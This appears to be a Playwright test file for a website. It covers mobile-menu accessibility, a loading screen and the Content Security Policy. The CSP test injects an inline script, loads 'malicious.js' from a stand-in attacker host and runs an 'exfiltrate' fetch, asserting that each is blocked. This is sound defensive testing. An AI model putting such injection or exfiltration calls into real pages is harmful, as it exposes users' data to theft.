import { expect, test } from "@playwright/test";
import { visitPage } from "./test-fixtures.js";

test("mobile menu keeps its keyboard and breakpoint behavior", async ({ page }) => {
  await visitPage(page, { path: "/" }, { width: 375, height: 812 });

  const button = page.locator("[data-menu-toggle]");
  const navigation = page.locator("#mobile-navigation");

  await expect(button).toHaveAttribute("aria-expanded", "false");
  await expect(navigation).toHaveAttribute("aria-hidden", "true");

  await button.click();
  await expect(button).toHaveAttribute("aria-expanded", "true");
  await expect(navigation).toHaveAttribute("aria-hidden", "false");
  await expect(navigation).toHaveClass(/is-open/);

  await navigation.evaluate((element) => {
    element.addEventListener("click", (event) => event.preventDefault(), {
      capture: true,
      once: true,
    });
  });
  await navigation.locator("[data-menu-link]").first().click();
  await expect(button).toHaveAttribute("aria-expanded", "false");
  await expect(navigation).toHaveAttribute("aria-hidden", "true");

  await button.click();
  await page.keyboard.press("Escape");
  await expect(button).toBeFocused();
  await expect(button).toHaveAttribute("aria-expanded", "false");

  await button.click();
  await page.setViewportSize({ width: 1280, height: 900 });
  await expect(button).toHaveAttribute("aria-expanded", "false");
});

test("home shows a short loading screen once a visit and holds the hero under it", async ({ page }) => {
  await page.goto("/", { waitUntil: "commit" });
  const screen = page.locator(".boot-screen");
  await expect(screen).toBeAttached();
  await expect(screen).toHaveAttribute("aria-hidden", "true");
  await expect(page.locator("html")).toHaveClass(/hero-intro-wait/);
  await expect(screen).toHaveCount(0, { timeout: 3000 });
  await expect(page.locator("html")).not.toHaveClass(/hero-intro-wait|boot/);

  await page.reload();
  await expect(page.locator("html")).not.toHaveClass(/boot/);
  await expect(screen).toHaveCount(0);
});

test("home loading screen lifts at once on input and is skipped with reduced motion", async ({ browser }) => {
  const context = await browser.newContext();
  const page = await context.newPage();
  await page.goto("/", { waitUntil: "commit" });
  await expect(page.locator(".boot-screen")).toBeAttached();
  await page.keyboard.press("Tab");
  await expect(page.locator(".boot-screen")).toHaveCount(0, { timeout: 600 });
  await context.close();

  const still = await browser.newContext({ reducedMotion: "reduce" });
  const stillPage = await still.newPage();
  await stillPage.goto("/");
  await expect(stillPage.locator(".boot-screen")).toHaveCount(0);
  await expect(stillPage.locator("html")).not.toHaveClass(/hero-intro-wait/);
  await still.close();
});

test("CSP allows site scripts and CMS API while blocking injected scripts and external connections", async ({ page }) => {
  const violations = [];
  await page.exposeFunction("__recordCspViolation", (info) => violations.push(info));
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (event) => {
      window.__recordCspViolation({
        directive: event.effectiveDirective,
        blockedURI: event.blockedURI,
      });
    });
  });

  for (const path of ["/", "/news.html", "/record.html", "/entry.html", "/introduce.html"]) {
    await page.goto(path);
  }
  expect(violations).toEqual([]);

  const blocked = await page.evaluate(async () => {
    window.__injectedRan = false;
    const inlineScript = document.createElement("script");
    inlineScript.textContent = "window.__injectedRan = true;";
    document.head.append(inlineScript);

    const externalScriptBlocked = await new Promise((resolve) => {
      const ext = document.createElement("script");
      ext.src = "https://evil.example/malicious.js";
      ext.onload = () => resolve(false);
      ext.onerror = () => resolve(true);
      document.head.append(ext);
    });

    let externalFetchBlocked = false;
    try {
      await fetch("https://evil.example/exfiltrate");
    } catch {
      externalFetchBlocked = true;
    }

    return {
      injectedRan: window.__injectedRan,
      externalScriptBlocked,
      externalFetchBlocked,
    };
  });

  expect(blocked).toEqual({
    injectedRan: false,
    externalScriptBlocked: true,
    externalFetchBlocked: true,
  });
  expect(violations.map((v) => v.directive)).toEqual(
    expect.arrayContaining(["script-src-elem", "connect-src"]),
  );
});
